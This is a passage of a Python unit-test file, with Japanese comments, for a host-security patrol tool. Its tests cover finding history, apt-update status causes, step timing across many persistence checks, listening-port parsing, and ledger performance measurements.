        self.assertEqual(cand["duplicate_excess"], 1)
        self.assertIsNone(cand["confirmed_false_positives"])
        self.assertNotIn("192.0.2.1", json.dumps(out))
        self.assertNotIn("user@example", json.dumps(out))

    def test_empty_and_single_run_and_bad_gap(self):
        out = orina_patrol.summarize_patrol_history([])
        self.assertEqual(out["runs"], 0)
        self.assertIsNone(out["latest"])
        self.assertIsNone(out["diff"])
        single = orina_patrol.summarize_patrol_history([
            self._row("2026-12-11T01:00:00+09:00",
                      "R-ORINA-OK", "patrol")])
        self.assertEqual(single["runs"], 1)
        self.assertIsNone(single["previous"])
        self.assertEqual(single["diff"]["new"], [])
        self.assertIsNone(single["diff"]["findings_delta"])
        self.assertEqual(
            single["false_positive_candidates"]["by_class"]
            ["expected-allow"], 1)
        for bad in (0, -1, True, 1.5, "300", None):
            with self.assertRaises(ValueError):
                orina_patrol.summarize_patrol_history(
                    [], run_gap_seconds=bad)

    def test_apt_unknown_causes_and_streaks_by_cause(self):
        # 3原因は生成側の cause と、cause の無い旧行の要約文型の
        # どちらからでも同じ分類へ寄る。文型に合わない行と
        # Windows側の同ルールは apt の原因へ混ぜない
        generated = {
            "command-failed": orina_patrol.check_apt_updates(
                run=lambda cmd: (100, ""), exists=lambda path: False),
            "lists-missing": orina_patrol.check_apt_updates(
                run=lambda cmd: (0, "Listing...\n"),
                exists=lambda path: False, lists_mtime=None,
                update_in_progress=False, now=1_000_000),
            "lists-stale": orina_patrol.check_apt_updates(
                run=lambda cmd: (0, "Listing...\n"),
                exists=lambda path: False, lists_mtime=1_000_000,
                update_in_progress=False,
                now=1_000_000 + 30 * 86400),
        }
        for cause, findings in generated.items():
            self.assertEqual([f.cause for f in findings], [cause])
            # 取得失敗は command-failed だけ。一覧側は apt 成功済み
            self.assertEqual(
                orina_patrol._is_acquisition_failure(findings[0]),
                cause == "command-failed", cause)
        def row(hour, cause=None, reason=None, subject="local:apt"):
            detail = {"count": 1, "subject": subject}
            if cause:
                detail["cause"] = cause
            return {"ts": f"2026-12-11T{hour:02d}:00:00+09:00",
                    "source": "orina:patrol",
                    "action": "orina_patrol_finding",
                    "rule_id": "R-ORINA-UPDATE-UNKNOWN",
                    "decision_reason": reason or "",
                    "detail": detail}
        rows = [
            # 旧行2回 (要約文型) → detail 付き1回で同じ原因が続く
            row(1, reason=generated["lists-missing"][0].summary),
            row(2, reason=generated["lists-missing"][0].summary),
            row(3, cause="lists-missing"),
            # 原因が変わると原因別の連続は切れ、全体の連続は続く
            row(4, cause="command-failed"),
            row(5, reason=generated["lists-stale"][0].summary),
            row(6, cause="lists-stale"),
            row(7, reason="自由文の理由"),
            row(8, cause="lists-stale", subject="windows:update"),
        ]
        out = orina_patrol.summarize_patrol_history(rows)
        apt = out["apt_update_unknown"]
        self.assertEqual(apt["rows"], 7)
        self.assertEqual(apt["runs_with_finding"], 7)
        self.assertEqual(apt["by_cause"], {
            "command-failed": 1, "lists-missing": 3,
            "lists-stale": 2, "unclassified": 1})
        self.assertEqual(apt["by_classification_source"], {
            "detail": 3, "legacy-summary": 3, "none": 1})
        self.assertEqual(apt["acquisition_failure_rows"], 1)
        self.assertEqual(apt["lists_rows"], 5)
        self.assertEqual(apt["unclassified_rows"], 1)
        # 最新回は Windows側だけなので apt の連続は0へ切れる
        self.assertEqual(apt["latest_causes"], [])
        self.assertEqual(apt["current_streak_runs"], 0)
        self.assertEqual(apt["current_streak_by_cause"], {})
        # 最新回が lists-stale の時点では全体7回・原因別2回
        apt6 = orina_patrol.summarize_patrol_history(
            rows[:6])["apt_update_unknown"]
        self.assertEqual(apt6["current_streak_runs"], 6)
        self.assertEqual(apt6["current_streak_by_cause"],
                         {"lists-stale": 2})
        empty = orina_patrol.summarize_patrol_history(
            [])["apt_update_unknown"]
        self.assertEqual(empty["rows"], 0)
        self.assertEqual(empty["current_streak_runs"], 0)
        self.assertNotIn("自由文", json.dumps(out, ensure_ascii=False))

    def test_patrol_records_apt_cause_and_timing_excludes_lists(self):
        quiet = mock.Mock(return_value=[])
        missing = mock.Mock(return_value=[orina_patrol.Finding(
            rule_id="R-ORINA-UPDATE-UNKNOWN", subject="local:apt",
            summary="一覧が無い", cause="lists-missing")])
        with tempfile.TemporaryDirectory() as tmp, mock.patch.multiple(
                orina_patrol, check_listening=quiet,
                check_local_sshd=quiet, check_apt_updates=missing,
                check_ledger=quiet, check_baseline=quiet):
            ledger_path = os.path.join(tmp, "ledger.jsonl")
            result = orina_patrol.patrol(
                ledger_path=ledger_path,
                baseline_path=os.path.join(tmp, "base.json"),
                check_secrets=False)
            rows = [json.loads(line) for line in
                    pathlib.Path(ledger_path).read_text(
                        encoding="utf-8").splitlines()]
        # 一覧なしは確認不能でも取得失敗0件、原因だけが残る
        self.assertEqual(result["timing"]["acquisition_failures"], 0)
        self.assertEqual(result["timing"]["failures_by_step"], {})
        self.assertEqual(result["timing"]["unknown_by_cause"],
                         {"lists-missing": 1})
        self.assertEqual(rows[0]["detail"], {
            "count": 1, "subject": "local:apt",
            "cause": "lists-missing"})


class PatrolTimingTest(unittest.TestCase):
    def test_step_durations_and_failure_breakdown(self):
        quiet = mock.Mock(return_value=[])
        unknown = mock.Mock(return_value=[orina_patrol.Finding(
            rule_id="R-ORINA-UPDATE-UNKNOWN", subject="local:apt",
            summary="確認できない")])
        boom = mock.Mock(side_effect=RuntimeError("secret-path-xyz"))
        ticks = iter([0.0, 0.0, 0.010, 0.010, 0.012, 0.012,
                      0.042, 0.042] + [x / 1000 for x in range(43, 139)
                                for _ in (0, 1)] + [0.138, 0.139])
        with tempfile.TemporaryDirectory() as tmp, mock.patch.multiple(
                orina_patrol, check_listening=boom,
                check_local_sshd=quiet, check_apt_updates=unknown,
                check_ledger=quiet, check_baseline=quiet,
                check_authorized_keys=quiet, check_user_units=quiet,
                check_crontab=quiet, check_shell_rc=quiet,
                check_autostart=quiet,
                check_git_config=quiet,
                check_environment_d=quiet,
                check_dbus_services=quiet,
                check_desktop_entries=quiet,
                check_python_startup=quiet,
                check_native_messaging=quiet,
                check_fish_startup=quiet,
                check_editor_startup=quiet,
                check_terminal_startup=quiet,
                check_session_startup=quiet,
                check_systemd_generators=quiet,
                check_ld_preload=quiet,
                check_system_cron=quiet,
                check_system_units=quiet,
                check_pam_config=quiet,
                check_sudoers_config=quiet,
                check_privileged_accounts=quiet,
                check_udev_rules=quiet,
                check_kernel_module_config=quiet,
                check_apt_config=quiet,
                check_system_shell_startup=quiet,
                check_ca_trust=quiet,
                check_name_resolution=quiet,
                check_system_package_repos=quiet,
                check_system_generators=quiet,
                check_polkit_rules=quiet,
                check_network_hooks=quiet,
                check_logrotate_config=quiet,
                check_sysctl_config=quiet,
                check_sysv_init=quiet,
                check_tmpfiles_sysusers=quiet,
                check_boot_hooks=quiet,
                check_boot_loader=quiet,
                check_motd_scripts=quiet,
                check_binfmt_config=quiet,
                check_scheduled_jobs=quiet,
                check_launchd_jobs=quiet,
                check_audit_config=quiet,
                check_syslog_config=quiet,
                check_firewall_config=quiet,
                check_vpn_config=quiet,
                check_fail2ban_config=quiet,
                check_cloud_init_config=quiet,
                check_container_runtime_config=quiet,
                check_mail_config=quiet,
                check_web_server_config=quiet,
                check_database_config=quiet,
                check_directory_service_config=quiet,
                check_display_manager_config=quiet,
                check_file_sharing_config=quiet,
                check_proxy_config=quiet,
                check_dns_server_config=quiet,
                check_dhcp_server_config=quiet,
                check_time_sync_config=quiet,
                check_backup_config=quiet,
                check_monitoring_config=quiet,
                check_message_broker_config=quiet,
                check_ci_runner_config=quiet,
                check_mac_policy_config=quiet,
                check_package_signing_keys=quiet,
                check_account_defaults=quiet,
                check_mount_config=quiet,
                check_openssl_config=quiet,
                check_ssh_config=quiet,
                check_gradle_init=quiet,
                check_credential_exec=quiet,
                check_gnupg_config=quiet,
                check_ssh_host_trust=quiet,
                check_http_client_config=quiet,
                check_browser_extensions=quiet,
                check_ide_extensions=quiet,
                check_mcp_servers=quiet,
                check_agent_hooks=quiet,
                check_agent_permissions=quiet,
                check_agent_instructions=quiet,
                check_dev_autoexec=quiet,
                check_kubeconfig_trust=quiet,
                check_helm_repos=quiet,
                check_terraform_config=quiet,
                check_ansible_config=quiet,
                check_vagrant_config=quiet,
                check_packer_plugins=quiet,
                check_package_config=quiet,
                check_alt_shell_startup=quiet,
                check_windows_autostart=quiet,
                check_windows_tasks=quiet,
                check_windows_services=quiet,
                check_windows_registry_persistence=quiet,
                check_windows_wmi_persistence=quiet):
            result = orina_patrol.patrol(
                ledger_path=os.path.join(tmp, "ledger.jsonl"),
                baseline_path=os.path.join(tmp, "base.json"),
                check_secrets=False, record=False,
                clock=lambda: next(ticks))
        timing = result["timing"]
        self.assertEqual(
            [(r["step"], r["duration_ms"]) for r in timing["steps"]],
            [("listening", 10.0), ("local-sshd", 2.0),
             ("apt-updates", 30.0), ("ledger", 1.0),
             ("baseline", 1.0), ("authorized-keys", 1.0),
             ("user-units", 1.0), ("crontab", 1.0),
             ("shell-rc", 1.0), ("autostart", 1.0),
             ("git-config", 1.0), ("environment-d", 1.0),
             ("dbus-services", 1.0), ("desktop-entries", 1.0),
             ("python-startup", 1.0),
             ("native-messaging", 1.0), ("fish-startup", 1.0),
             ("editor-startup", 1.0),
             ("terminal-startup", 1.0),
             ("session-startup", 1.0),
             ("systemd-generators", 1.0),
             ("ld-preload", 1.0), ("system-cron", 1.0),
             ("system-units", 1.0), ("pam-config", 1.0),
             ("sudoers-config", 1.0),
             ("privileged-accounts", 1.0),
             ("udev-rules", 1.0),
             ("kernel-module-config", 1.0),
             ("apt-config", 1.0),
             ("system-shell-startup", 1.0),
             ("ca-trust", 1.0),
             ("name-resolution", 1.0),
             ("system-package-repos", 1.0),
             ("system-generators", 1.0),
             ("polkit-rules", 1.0),
             ("network-hooks", 1.0),
             ("logrotate-config", 1.0),
             ("sysctl-config", 1.0),
             ("sysv-init", 1.0),
             ("tmpfiles-sysusers", 1.0),
             ("boot-hooks", 1.0), ("boot-loader", 1.0),
             ("motd-scripts", 1.0),
             ("binfmt-config", 1.0),
             ("scheduled-jobs", 1.0),
             ("launchd-jobs", 1.0),
             ("audit-config", 1.0),
             ("syslog-config", 1.0),
             ("firewall-config", 1.0),
             ("vpn-config", 1.0),
             ("fail2ban-config", 1.0),
             ("cloud-init-config", 1.0),
             ("container-runtime-config", 1.0),
             ("mail-config", 1.0),
             ("web-server-config", 1.0),
             ("database-config", 1.0),
             ("directory-service-config", 1.0),
             ("display-manager-config", 1.0),
             ("file-sharing-config", 1.0),
             ("proxy-config", 1.0),
             ("dns-server-config", 1.0),
             ("dhcp-server-config", 1.0),
             ("time-sync-config", 1.0),
             ("backup-config", 1.0),
             ("monitoring-config", 1.0),
             ("message-broker-config", 1.0),
             ("ci-runner-config", 1.0),
             ("mac-policy-config", 1.0),
             ("package-signing-keys", 1.0),
             ("account-defaults", 1.0),
             ("mount-config", 1.0),
             ("openssl-config", 1.0),
             ("ssh-config", 1.0), ("gradle-init", 1.0),
             ("credential-exec", 1.0),
             ("gnupg-config", 1.0),
             ("ssh-host-trust", 1.0),
             ("http-client-config", 1.0),
             ("browser-extensions", 1.0),
             ("ide-extensions", 1.0),
             ("mcp-servers", 1.0),
             ("agent-hooks", 1.0),
             ("agent-permissions", 1.0),
             ("agent-instructions", 1.0),
             ("dev-autoexec", 1.0),
             ("kubeconfig-trust", 1.0),
             ("helm-repos", 1.0),
             ("terraform-config", 1.0),
             ("ansible-config", 1.0),
             ("vagrant-config", 1.0),
             ("packer-plugins", 1.0),
             ("package-config", 1.0),
             ("alt-shell-startup", 1.0),
             ("windows-autostart", 1.0),
             ("windows-tasks", 1.0),
             ("windows-services", 1.0),
             ("windows-registry-persistence", 1.0),
             ("windows-wmi-persistence", 1.0)])
        self.assertEqual(timing["checks_ms"], 138.0)
        self.assertEqual(timing["record_ms"], 1.0)
        self.assertEqual(timing["total_ms"], 139.0)
        self.assertEqual(timing["slowest_step"], "apt-updates")
        # 例外で落ちたステップも確認不能も取得失敗として数え、
        # 後続ステップは止まらない
        self.assertEqual(timing["acquisition_failures"], 2)
        self.assertEqual(timing["failures_by_step"],
                         {"listening": 1, "apt-updates": 1})
        self.assertEqual(timing["steps"][0]["error"], "RuntimeError")
        self.assertEqual(
            [f.rule_id for f in result["findings"]],
            ["R-ORINA-CHECK-FAILED", "R-ORINA-UPDATE-UNKNOWN"])
        self.assertEqual(result["boundary"], 2)
        # 例外本文 (パス等を含みうる) は所見にも計測にも残さない
        blob = json.dumps(timing) + "".join(
            f.summary + f.proposal for f in result["findings"])
        self.assertNotIn("secret-path-xyz", blob)

    def test_missing_command_and_timeout_are_unknown_not_crash(self):
        # ss/apt/tailscale/ssh が無い環境や時間切れでも例外で
        # 落ちず、確認できなかった所見になる (合成)
        self.assertEqual(
            orina_patrol._run(["orina-no-such-command-xyz"]), (127, ""))
        import sys
        self.assertEqual(orina_patrol._run(
            [sys.executable, "-c", "import time; time.sleep(5)"],
            timeout=0.1), (124, ""))
        findings = orina_patrol.check_listening(
            run=lambda cmd, timeout=30: orina_patrol._run(
                ["orina-no-such-command-xyz"]))
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-LISTENING-UNKNOWN"])

    def test_listening_failure_is_not_silent_and_offline_not_failure(
            self):
        findings = orina_patrol.check_listening(
            run=lambda cmd, timeout=30: (1, ""))
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-LISTENING-UNKNOWN"])
        self.assertEqual(orina_patrol.check_listening(
            run=lambda cmd, timeout=30: (
                0, "LISTEN 0 4096 127.0.0.1:8642 0.0.0.0:*\n")), [])
        for rule, expected in (
                ("R-ORINA-LISTENING-UNKNOWN", True),
                ("R-ORINA-HOST-UNREACHABLE", True),
                ("R-ORINA-CHECK-FAILED", True),
                ("R-ORINA-HOST-OFFLINE", False),
                ("R-ORINA-PUBLIC-PORT", False),
                ("R-ORINA-OK", False)):
            finding = orina_patrol.Finding(
                rule_id=rule, subject="x", summary="y")
            self.assertEqual(
                orina_patrol._is_acquisition_failure(finding),
                expected, rule)

    def test_listening_empty_or_unreadable_output_is_unknown(self):
        # 終了コード0でも空・読めない出力を「待ち受け0件」と
        # 扱うと、測れていないのに異常なしで沈黙する (合成)。
        # 見出しだけの出力は本当に0件なので所見なしのまま
        for platform_name, outputs in (
                ("posix", ("", "hello world\n")),
                ("nt", ("", "hello\n"))):
            for out in outputs:
                findings = orina_patrol.check_listening(
                    run=lambda cmd, timeout=30, out=out: (0, out),
                    platform_name=platform_name)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-LISTENING-UNKNOWN"],
                    (platform_name, out))
        self.assertEqual(orina_patrol.check_listening(
            run=lambda cmd, timeout=30: (
                0, "State Recv-Q Send-Q Local Address:Port "
                   "Peer Address:Port\n"),
            platform_name="posix"), [])
        self.assertEqual(orina_patrol.check_listening(
            run=lambda cmd, timeout=30: (
                0, "  Proto  Local Address  Foreign Address"
                   "  State  PID\n"),
            platform_name="nt"), [])
        self.assertEqual(orina_patrol.check_listening(
            run=lambda cmd, timeout=30: (
                0, "  TCP    127.0.0.1:8642  0.0.0.0:0"
                   "  LISTENING  11\n"),
            platform_name="nt"), [])

    def test_listening_includes_public_udp(self):
        # TCPだけ見るとUDPの公開待ち受けを見逃す (合成)。
        # loopbackのUDPと接続済みUDPは所見にしない
        ss_out = ("Netid State Recv-Q Send-Q Local Address:Port "
                  "Peer Address:Port\n"
                  "tcp LISTEN 0 4096 127.0.0.1:8642 0.0.0.0:*\n"
                  "udp UNCONN 0 0 127.0.0.1:5353 0.0.0.0:*\n"
                  "udp UNCONN 0 0 0.0.0.0:53 0.0.0.0:*\n")
        cmds = []
        findings = orina_patrol.check_listening(
            run=lambda cmd, timeout=30: (cmds.append(cmd), (0, ss_out))[1],
            platform_name="posix")
        self.assertEqual(cmds, [["ss", "-tuln"]])
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-PUBLIC-PORT"])
        self.assertEqual(findings[0].count, 1)
        self.assertIn("53/udp", findings[0].proposal)
        netstat_out = ("  Proto  Local Address  Foreign Address"
                       "  State  PID\n"
                       "  TCP    127.0.0.1:8642  0.0.0.0:0"
                       "  LISTENING  11\n"
                       "  UDP    127.0.0.1:5353  *:*  11\n"
                       "  UDP    0.0.0.0:53  192.0.2.1:53  11\n"
                       "  UDP    [::]:5353  *:*  11\n")
        cmds = []
        findings = orina_patrol.check_listening(
            run=lambda cmd, timeout=30: (
                cmds.append(cmd), (0, netstat_out))[1],
            platform_name="nt")
        self.assertEqual(cmds, [["netstat", "-ano"]])
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-PUBLIC-PORT"])
        self.assertEqual(findings[0].count, 1)
        self.assertIn("5353/udp", findings[0].proposal)

    def test_listening_loopback_address_forms_not_public(self):
        # IPv6 loopback の非圧縮形・IPv4-mapped 形・ゾーン付きは
        # loopback だけの待ち受けで、公開ポートと誤報しない
        # (合成)。公開側の [::]・0.0.0.0 は従来どおり所見
        ss_out = ("Netid State Recv-Q Send-Q Local Address:Port "
                  "Peer Address:Port\n"
                  "tcp LISTEN 0 4096 [::ffff:127.0.0.1]:8080 "
                  "[::]:*\n"
                  "tcp LISTEN 0 4096 [0:0:0:0:0:0:0:1]:8081 "
                  "[::]:*\n"
                  "udp UNCONN 0 0 [::1%lo]:5353 [::]:*\n")
        findings = orina_patrol.check_listening(
            run=lambda cmd, timeout=30: (0, ss_out),
            platform_name="posix")
        self.assertEqual(findings, [])
        self.assertFalse(orina_patrol.is_loopback("[::]:22"))
        self.assertFalse(
            orina_patrol.is_loopback("[::ffff:192.0.2.1]:22"))
        self.assertFalse(orina_patrol.is_loopback("*:22"))

    def test_windows_substep_timing_reachable_and_unreachable(self):
        # 到達時は sshd / update の2回分、到達不能時は sshd の
        # 1回分だけが残り、接続先や出力は計測へ入らない
        replies = iter([(0, "PasswordAuthentication no\n"),
                        (0, "PENDING=0\nREBOOT=0\n")])
        ticks = iter([0.0, 0.250, 0.250, 1.750])
        rows = []
        findings = orina_patrol.check_windows_host(
            orina_patrol.WindowsHost("lenovo", "host-secret"),
            run=lambda cmd, timeout=30: next(replies),
            clock=lambda: next(ticks), timing=rows)
        self.assertEqual(findings, [])
        self.assertEqual(rows, [
            {"part": "sshd", "duration_ms": 250.0, "outcome": "ok"},
            {"part": "update", "duration_ms": 1500.0,
             "outcome": "ok"}])
        self.assertNotIn("host-secret", json.dumps(rows))

        for offline, outcome in ((False, "unreachable"),
                                 (True, "offline")):
            ticks = iter([0.0, 20.0])
            rows = []
            findings = orina_patrol.check_windows_host(
                orina_patrol.WindowsHost(
                    "fmv", "host-secret", expected_offline=offline),
                run=lambda cmd, timeout=30: (255, ""),
                clock=lambda: next(ticks), timing=rows)
            self.assertEqual(len(findings), 1)
            self.assertEqual(rows, [{
                "part": "sshd", "duration_ms": 20000.0,
                "outcome": outcome}])

        # 更新側だけ確認不能なら outcome で分かれる
        replies = iter([(0, "PasswordAuthentication no\n"),
                        (255, "")])
        ticks = iter([0.0, 0.1, 0.1, 0.3])
        rows = []
        findings = orina_patrol.check_windows_host(
            orina_patrol.WindowsHost("lenovo", "host-secret"),
            run=lambda cmd, timeout=30: next(replies),
            clock=lambda: next(ticks), timing=rows)
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-UPDATE-UNKNOWN"])
        self.assertEqual(rows[1]["outcome"], "unknown")

    def test_patrol_timing_carries_windows_substeps(self):
        quiet = mock.Mock(return_value=[])
        ticks = iter([0.0] * 220)
        with tempfile.TemporaryDirectory() as tmp, \
                mock.patch.multiple(
                    orina_patrol, check_listening=quiet,
                    check_local_sshd=quiet, check_apt_updates=quiet,
                    check_ledger=quiet, check_baseline=quiet,
                    check_windows_host=mock.Mock(
                        side_effect=lambda host, clock, timing: (
                            timing.append({
                                "part": "sshd", "duration_ms": 1.0,
                                "outcome": "unreachable"}),
                            [orina_patrol.Finding(
                                rule_id="R-ORINA-HOST-UNREACHABLE",
                                subject="windows:fmv:reachability",
                                summary="到達できない")])[1])):
            result = orina_patrol.patrol(
                ledger_path=os.path.join(tmp, "ledger.jsonl"),
                baseline_path=os.path.join(tmp, "base.json"),
                check_secrets=False, record=False,
                windows_hosts=[{"label": "fmv", "ssh": "host-x"}],
                clock=lambda: next(ticks))
        steps = {r["step"]: r for r in result["timing"]["steps"]}
        self.assertEqual(steps["windows:fmv"]["substeps"], [{
            "part": "sshd", "duration_ms": 1.0,
            "outcome": "unreachable"}])
        self.assertEqual(steps["listening"]["substeps"], [])
        self.assertEqual(
            result["timing"]["failures_by_step"],
            {"windows:fmv": 1})



class LedgerVerifyScalingTest(unittest.TestCase):
    def test_scaling_measurement_with_fake_clock(self):
        # 合成台帳が検証を通ることと、中央値・最小・最大・
        # 1行あたり・直線の傾きが測った値から出ることを確かめる
        durations_ms = [1, 2, 3, 10, 20, 30, 20, 40, 60]
        ticks = []
        now = 0.0
        for duration in durations_ms:
            ticks.append(now)
            now += duration / 1000
            ticks.append(now)
        tick_iter = iter(ticks)
        result = orina_patrol.measure_ledger_verify_scaling(
            sizes=(0, 10, 20), repeats=3,
            clock=lambda: next(tick_iter))
        self.assertTrue(result["synthetic"])
        rows = result["rows"]
        self.assertEqual([r["rows"] for r in rows], [0, 10, 20])
        self.assertEqual(rows[0]["bytes"], 0)
        self.assertLess(rows[1]["bytes"], rows[2]["bytes"])
        self.assertEqual(
            [(r["median_ms"], r["min_ms"], r["max_ms"]) for r in rows],
            [(2.0, 1.0, 3.0), (20.0, 10.0, 30.0), (40.0, 20.0, 60.0)])
        self.assertIsNone(rows[0]["median_us_per_row"])
        self.assertEqual(rows[1]["median_us_per_row"], 2000.0)
        self.assertEqual(result["slope_ms_per_row"], 2.0)
        self.assertEqual(result["intercept_ms"], 0.0)

    def test_scaling_measurement_rejects_bad_conditions(self):
        for sizes, repeats in (((), 1), ((-1,), 1), ((1.5,), 1),
                               ((True,), 1), ((10,), 0), ((10,), -1),
                               ((10,), True)):
            with self.assertRaises(ValueError):
                orina_patrol.measure_ledger_verify_scaling(
                    sizes=sizes, repeats=repeats)
        # 実時計でも小さい合成台帳は検証を通って測れる
        result = orina_patrol.measure_ledger_verify_scaling(
            sizes=(5,), repeats=2)
        self.assertEqual(result["rows"][0]["rows"], 5)
        self.assertGreater(result["rows"][0]["bytes"], 0)
        self.assertIsNone(result["slope_ms_per_row"])


class LedgerAppendScalingTest(unittest.TestCase):
    def test_append_scaling_measurement_with_fake_clock(self):
        # 合成台帳へ所見を追記でき、中央値・最小・最大・
        # 1件あたり・1行あたり・直線の傾きが測った値から出る
        durations_ms = [2, 4, 6, 20, 40, 60, 40, 80, 120]
        ticks = []
        now = 0.0
        for duration in durations_ms:
            ticks.append(now)
            now += duration / 1000
            ticks.append(now)
        tick_iter = iter(ticks)
        result = orina_patrol.measure_ledger_append_scaling(
            sizes=(0, 10, 20), repeats=3, findings=2,
            clock=lambda: next(tick_iter))
        self.assertTrue(result["synthetic"])
        rows = result["rows"]
        self.assertEqual([r["rows"] for r in rows], [0, 10, 20])
        self.assertEqual(rows[0]["bytes"], 0)
        self.assertLess(rows[1]["bytes"], rows[2]["bytes"])
        self.assertEqual(
            [(r["median_ms"], r["min_ms"], r["max_ms"]) for r in rows],
            [(4.0, 2.0, 6.0), (40.0, 20.0, 60.0),
             (80.0, 40.0, 120.0)])
        self.assertEqual(
            [r["median_ms_per_finding"] for r in rows],
            [2.0, 20.0, 40.0])
        self.assertIsNone(rows[0]["median_us_per_row"])
        self.assertEqual(rows[1]["median_us_per_row"], 2000.0)
        self.assertEqual(result["slope_ms_per_row"], 2.0)
        self.assertEqual(result["intercept_ms"], 0.0)

    def test_append_scaling_measurement_rejects_bad_conditions(self):
        for sizes, repeats, findings in (
                ((), 1, 1), ((-1,), 1, 1), ((1.5,), 1, 1),
                ((True,), 1, 1), ((10,), 0, 1), ((10,), True, 1),
                ((10,), 1, 0), ((10,), 1, -1), ((10,), 1, True)):
            with self.assertRaises(ValueError):
                orina_patrol.measure_ledger_append_scaling(
                    sizes=sizes, repeats=repeats, findings=findings)
        # 実時計でも小さい合成台帳へ追記して測れる
        result = orina_patrol.measure_ledger_append_scaling(
            sizes=(5,), repeats=2, findings=3)
        self.assertEqual(result["rows"][0]["rows"], 5)
        self.assertGreater(result["rows"][0]["bytes"], 0)
        self.assertGreater(result["rows"][0]["median_ms"], 0)
        self.assertIsNone(result["slope_ms_per_row"])


class PatrolRunsSummaryTest(unittest.TestCase):
    def _payload(self, keys, total_ms, step_ms, failures=0):
        findings = [
            orina_patrol.Finding(rule_id=rule, subject=subject,
                                 summary="合成")
            for rule, subject in keys]
        return {
            "findings": findings,
            "allow": sum(1 for f in findings if f.verdict == "allow"),
            "boundary": sum(1 for f in findings
                            if f.verdict == "boundary"),
            "deny": sum(1 for f in findings if f.verdict == "deny"),
            "timing": {
                "steps": [{"step": "apt-updates",
                           "duration_ms": step_ms,
                           "findings": len(findings),
                           "acquisition_failures": failures,
                           "unknown_by_cause": {},
                           "error": "", "substeps": []}],
                "checks_ms": total_ms, "record_ms": 0.0,
                "total_ms": total_ms,
                "acquisition_failures": failures,
                "failures_by_step": {},
                "unknown_by_cause": ({"lists-missing": 1}
                                     if failures else {}),
                "slowest_step": "apt-updates",
            },
        }

    def test_stability_transitions_and_timing_stats(self):
        a = ("R-ORINA-SSH-PASSWORD", "local-sshd")
        b = ("R-ORINA-UPDATE-UNKNOWN", "apt")
        c = ("R-ORINA-UPDATES-PENDING", "apt")
        # b は出る→消える→出る (flapping)、c は最後に新規、
        # a は全回継続。2回目は a の重複超過1件
        payloads = [
            self._payload([a, b], 10.0, 6.0, failures=1),
            self._payload([a, a], 20.0, 12.0),
            self._payload([a, b, c], 30.0, 18.0, failures=1),
        ]
        result = orina_patrol.summarize_patrol_runs(payloads)
        self.assertEqual(result["runs"], 3)
        self.assertEqual(result["findings"]["per_run"], [2, 2, 3])
        self.assertEqual(
            result["findings"]["duplicate_excess_per_run"], [0, 1, 0])
        self.assertEqual(result["findings"]["unique_keys_ever"], 3)
        self.assertEqual(result["findings"]["keys_in_every_run"],
                         ["R-ORINA-SSH-PASSWORD|local-sshd"])
        transitions = result["transitions"]
        self.assertEqual(transitions["count"], 2)
        self.assertEqual(transitions["identical"], 0)
        self.assertEqual(transitions["new_total"], 2)
        self.assertEqual(transitions["resolved_total"], 1)
        self.assertEqual(
            transitions["persistent_per_transition"], [1, 1])
        self.assertEqual(transitions["flapping_keys"],
                         ["R-ORINA-UPDATE-UNKNOWN|apt"])
        total = result["timing"]["total"]
        self.assertEqual(
            (total["median_ms"], total["min_ms"], total["max_ms"],
             total["max_min_ratio"]), (20.0, 10.0, 30.0, 3.0))
        self.assertAlmostEqual(total["cv"], 0.408, places=3)
        step = result["timing"]["steps"]["apt-updates"]
        self.assertEqual(step["median_ms"], 12.0)
        self.assertEqual(result["timing"]["slowest_counts"],
                         {"apt-updates": 3})
        self.assertEqual(result["acquisition_failures"]["per_run"],
                         [1, 0, 1])
        self.assertEqual(
            result["acquisition_failures"]["unknown_by_cause_total"],
            {"lists-missing": 2})

    def test_empty_and_unsafe_subject_is_sanitized(self):
        self.assertEqual(orina_patrol.summarize_patrol_runs([]),
                         {"runs": 0, "findings": None,
                          "transitions": None, "timing": None,
                          "acquisition_failures": None})
        payload = self._payload(
            [("R-ORINA-SSH-PASSWORD", "/home/someone/secret")],
            5.0, 5.0)
        result = orina_patrol.summarize_patrol_runs([payload, payload])
        self.assertEqual(result["findings"]["keys_in_every_run"],
                         ["R-ORINA-SSH-PASSWORD|unknown-subject"])
        self.assertEqual(result["transitions"]["identical"], 1)
        self.assertNotIn("someone", json.dumps(result))
        # 記録なし巡回の record_ms のような分解能以下の平均では
        # 変動係数を出さない
        self.assertIsNone(
            orina_patrol._duration_stats([0.0, 0.001])["cv"])


class DuplicateExcessMeasureTest(unittest.TestCase):
    def _row(self, ts, rule, subject):
        return {"ts": ts, "source": "orina:patrol",
                "action": "orina_patrol_finding", "rule_id": rule,
                "detail": {"count": 1, "subject": subject}}

    def test_inflation_and_pending_repeats_are_separate(self):
        rows = []
        for hour in ("01", "02", "03"):
            # SECRET-PERMS は理由違いで毎回2行、他は各1行
            rows += [
                self._row(f"2026-12-11T{hour}:00:00+09:00",
                          "R-ORINA-SECRET-PERMS", "secret:aws-dir"),
                self._row(f"2026-12-11T{hour}:00:01+09:00",
                          "R-ORINA-SECRET-PERMS", "secret:aws-dir"),
                self._row(f"2026-12-11T{hour}:00:02+09:00",
                          "R-ORINA-UPDATE-UNKNOWN", "local:apt"),
            ]
        pending_items = [
            {"action": "orina_patrol_finding",
             "rule_id": "R-ORINA-SECRET-PERMS",
             "subject": "secret:aws-dir", "repeats": 6},
            {"action": "orina_patrol_finding",
             "rule_id": "R-ORINA-UPDATE-UNKNOWN",
             "subject": "local:apt", "repeats": 3},
            # 巡回以外 (SSH集計) はキー集約の対象外で1件ずつ残る
            {"action": "guardian_ssh_source",
             "rule_id": "R-GUARDIAN-KNOWN",
             "subject": "known", "repeats": 1},
        ]
        out = orina_patrol.measure_duplicate_excess(
            rows, pending_items)
        self.assertEqual(out["runs"], 3)
        self.assertEqual(out["findings_per_run"], [3, 3, 3])
        self.assertEqual(out["unique_keys_per_run"], [2, 2, 2])
        self.assertEqual(out["duplicate_excess_per_run"], [1, 1, 1])
        self.assertEqual(
            (out["findings_total"], out["unique_key_slots"],
             out["duplicate_excess_total"]), (9, 6, 3))
        self.assertEqual(out["inflation_ratio"], 1.5)
        self.assertEqual(out["excess_share"], 0.333)
        self.assertEqual(out["by_verdict_before"]["boundary"], 9)
        self.assertEqual(
